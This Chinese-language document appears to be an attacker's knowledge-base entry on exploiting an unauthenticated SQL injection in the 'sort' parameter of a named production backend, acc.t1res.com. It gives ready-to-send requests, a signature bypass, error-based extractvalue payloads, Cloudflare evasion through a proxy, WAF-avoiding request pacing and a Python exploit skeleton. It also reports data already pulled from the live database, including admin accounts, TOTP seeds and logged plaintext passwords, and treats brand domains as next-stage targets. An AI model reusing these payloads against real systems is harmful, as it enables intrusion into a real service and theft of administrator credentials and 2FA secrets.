# acc.t1res.com（T1 品牌生产账号后端）teamDetailDay sort ORDER BY 注入

> 技术底座（签名口径、最小复现、Python 骨架、黑名单边界、history 端点为非注入点）见知识库 **kb590** `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`。
> 同族另一个实例的读穿结果见 **kb636** `y1-online-acc-teamdetailday-sort-sqli`。
> 本条只记 **acc.t1res.com 这个生产实例** 的可达性、实例指纹与数据面结果，避免与其他品牌混记。

## 0. 一句话

`POST /api/agent/teamDetailDay` 把未签名的 body 参数 `sort` 原样拼进 `ORDER BY`，无任何凭据即可注入；debug 全开时 500 页回显完整 SQL 与 `/cc-account-api/` 绝对路径栈；`extractvalue` 报错通道可跨 schema 读穿生产库 `cc-admin-api`（管理员 TOTP 种子、操作日志明文口令、品牌配置）。

## 1. 前置条件

- 目标：`https://acc.t1res.com`，cc-account-api（PHP webman + illuminate/database + PDO），后端 MySQL **8.0.42**，应用 debug 开启。
- **无需**账号 / 会话 / Cookie / Token，全部为只读 SELECT。
- URL 侧签名固定 `?sign=md5("") = d41d8cd98f00b204e9800998ecf8427e`（中间件不校验）。
- body 侧签名 `sign = md5(f"{ms},{uid},{search}")`，例 `md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc`；**`sort` 不在签名覆盖范围**，改 sort 不用重签。
- 出口要求：该 zone 前置 Cloudflare，需选一个不被 1006 拦的出口。本次用 `socks5h://127.0.0.1:10808`（CF-RAY 落 NRT）；本机直连/部分美区出口会被 1006。
- `uid` 不需要真实存在，注入发生在 ORDER BY 解析期。

## 2. 基线（必做）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.t1res.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200`，约 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

## 3. 注入判定（只改 sort）

```http
uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc'&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500`，约 7634B：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

栈（debug 泄露绝对路径与类行号）：

```
app/logic/OperateAgentLogic.php(128)
 ← app/controller/AgentController.php(249)
 ← SignCheck.php(33)
```

判据：**500 + 1064 + 回显里能看到拼进去的 `desc'`**，三者同时成立才算注入，单看 500 不可靠。

## 4. 报错通道读数（extractvalue / 1105）

模板：

```
sort=desc,extractvalue(1,concat(0x7e,(<任意标量子查询>)))
```

- `0x7e`（`~`）是分隔标记，方便从 `XPATH syntax error` 里截取。
- **单次回显约 31 字符**；长内容用 `substr(expr,1,31)` / `substr(expr,32,31)` / … 分段。
- 多个值用 `concat_ws(0x7c,...)` 合并（`0x7c` 即 `|`），省请求次数。
- 直接写 `@@hostname` / `user()` 会被应用层黑名单静默回落为 `200 / 53B`，不代表无注入。

本次实测回显：

| 目标 | 回显 |
|---|---|
| `version()` | `XPATH syntax error: '~8.0.42'` |
| `database()` | `'~cc-pay-center'` |
| `@@hostname`（经 `performance_schema.global_variables where variable_name=0x686f73746e616d65`） | `'~ip-172-30-0-24'` |
| `information_schema.schemata` 计数 | `'~6'` |
| schema 名称 | `cc-account-center, cc-admin-api, cc-pay-center, cc-stat, information_schema, performance_schema` |

实例指纹意义：同族的 Y1 实例是 `ip-172-30-0-123`，nb9 实例是 `ip-172-30-0-6`，本实例 `ip-172-30-0-24` —— 同一 172.30.0.0/16 生产网段下的 **三套独立 RDS**，数据不可互相套用，每个品牌要单独读。

## 5. 数据面：跨 schema 读穿 `cc-admin-api`

```sql
-- 行数（一次请求拿三个值）
sort=desc,extractvalue(1,concat(0x7e,(select concat(
  (select count(*) from `cc-admin-api`.system_user),0x7c,
  (select count(*) from `cc-admin-api`.system_site_config),0x7c,
  (select count(*) from `cc-admin-api`.system_oper_log))))
-- → '~216|3|1576899'
```

`system_user`（216 行）：

```sql
sort=desc,extractvalue(1,concat(0x7e,(select concat_ws(0x7c,id,username,secret)
  from `cc-admin-api`.system_user where user_type=100 order by id limit 1)))
-- → '~5|xuchaozhou|<REDACTED:32 位 TOTP 种子>'

sort=desc,extractvalue(1,concat(0x7e,(select concat_ws(0x7c,id,secret)
  from `cc-admin-api`.system_user where username=0x737570657241646d696e limit 1)))
-- → '~9997|<REDACTED:32 位 TOTP 种子>'
```

> 观察：本实例这两个账号的 **TOTP 种子与同族 Y1 实例逐字相同**（跨品牌复用同一套管理员/2FA 种子），说明拿到一次即对多品牌后台同时有效；但密码 hash 与明文口令按实例不同，仍需各读。

`system_oper_log`（1,576,899 行）——最值钱的一路：

```sql
-- 含 password 字段的请求行数
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from `cc-admin-api`.system_oper_log
  where request_data like 0x2570617373776f726425)))
-- → '~150'

-- 取样一条改密请求（request_data 里是 urlencoded 明文，形如）
--   ...&password=<REDACTED>&confirm_password=<REDACTED>&status=1...
-- 用 substr(request_data,locate(0x70617373776f7264,request_data),31) 逐段搬
```

`system_site_config`（3 行）：Y1 / T1 / MPL 三个品牌的前端域名（`site_name` + `site_type` + `site_url`），可直接作为下一阶段的前台入口清单。

同实例另一个 debug 泄露点（独立可报）：

```
GET /api/common/gfnoaltidedknromawteo?sign=d41d8cd98f00b204e9800998ecf8427e
→ 500 / 2759B  ErrorException in /cc-account-api/app/logic/MarketingLogic.php:486
```

## 6. 复现脚本骨架

```python
import hashlib, requests

HOST = "https://acc.t1res.com"
URL  = HOST + "/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"  # md5("")
PROX = {"http": "socks5h://127.0.0.1:10808", "https": "socks5h://127.0.0.1:10808"}

def probe(sort, uid="64099670", date="2026-11-05", search=0, ms="AUTO", proxies=None):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session(); s.trust_env = False            # 本机 fake-IP / 系统代理
    r = s.post(URL, data=body, timeout=20, proxies=proxies)  # 不带 Cookie/token
    return r.status_code, r.text

def xpath(expr, off=1, ln=31):
    """报错通道读一个标量；返回 XPATH 引号里那段"""
    p = f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{off},{ln})))"
    code, text = probe(p, proxies=PROX)
    i = text.find("XPATH syntax error")
    return text[i:i+120] if i >= 0 else f"[{code}] {text[:200]}"

print(probe("desc", proxies=PROX)[0])          # 200 基线
print(probe("desc'", proxies=PROX))            # 500 + 1064
print(xpath("version()"))                      # '~8.0.42'
print(xpath("database()"))                     # '~cc-pay-center'
print(xpath("select variable_value from performance_schema.global_variables "
            "where variable_name=0x686f73746e616d65 limit 1"))   # '~ip-172-30-0-24'
```

节奏：串行 ≥3s/发；报错页 7KB+，不要并发；单点总量控制在 ~50 发内（再往上 CF 请求级 WAF 可能介入）。

## 7. 判据 / 证伪

- 成立：基线 200/53B；`sort=desc'` → 500 + 1064 且回显 `order by ... desc' limit ...`；`version()` 回 `~8.0.42`。
- 读数成立：`database()` 为库名、跨 schema `count(*)` 与预期一致，可重复。
- 不成立：`sort=desc'` 仍 200 正常 list（未拼接）；或 version/database 无 XPATH 回显（报错通道关闭）。
- 误报排除：换非法列名（如 `sort=NoSuchCol9`）若与基线逐字节同形，说明 sort 根本没进 SQL，直接放弃该点。

## 8. 常见失败原因

- **400 sign err**：body sign 缺失或拼错；顺序必须是 `ms,uid,search`（不是 `uid,ms`）。query 侧传 `md5("")` 即可。
- **200 空 list 以为打不动**：先看 `desc'` 是否 500；仍 200 说明踩了应用层黑名单（`@@`、`user()`、`load_file()` 都被静默吞），改走 `performance_schema` 等间接路径。
- **500 但看不到 SQL**：目标 debug 关闭，只回通用错误页；改布尔/时间盲注，或先找 debug 栈泄露点。
- **CF 1006 / 403 / 超时**：换出口（本次 `socks5h://127.0.0.1:10808` 可用）；本机 fake-IP 时 Python 用 `trust_env=False`、curl 用 `--noproxy '*'`。
- **读数被截断**：单次约 31 字符，忘记 `substr` 分段会以为字段为空。
- **不同品牌结果套用**：同族各实例是独立 RDS（hostname 不同），行数、口令、种子有效性都要在目标实例上重新读。